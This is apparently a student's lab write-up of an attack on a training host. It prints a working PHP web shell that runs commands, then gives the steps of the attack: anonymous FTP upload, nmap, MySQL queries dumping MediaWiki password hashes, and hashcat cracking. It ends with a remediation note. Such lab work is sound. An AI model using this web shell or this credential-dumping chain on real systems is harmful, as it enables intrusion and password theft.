Technical:

Reverse shell file:

```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```

Commands

Uploading a file in ftp:

`ftp 10.0.5.25

`put`

`local-file` is the file you are uploading from your computer

`remote-file` is the name of the file after being uploaded will be on the remote server

`sudo nmap -A 10.0.5.25`

```
mysql -u root -p
show DATABASES;
use mediawiki
show TABLES;
describe user;
select user_name, user_password FROM user;
```

`cat rockyou.txt | egrep “^p” > pippinwordlist.txt`

`sudo hashcat -m12100 pippin-hash.txt -a0 pippin-wordlist.txt`

``

Reflection:
Where the administrator really messed up was allowing anonymous sign-on to FTP, which is where we were allowed to upload the shell wage to run `cat /etc/passwd`. This lead to our ability of cracking the root password. They should change the settings and create users to allow ftp intstead of allowing anonymous. 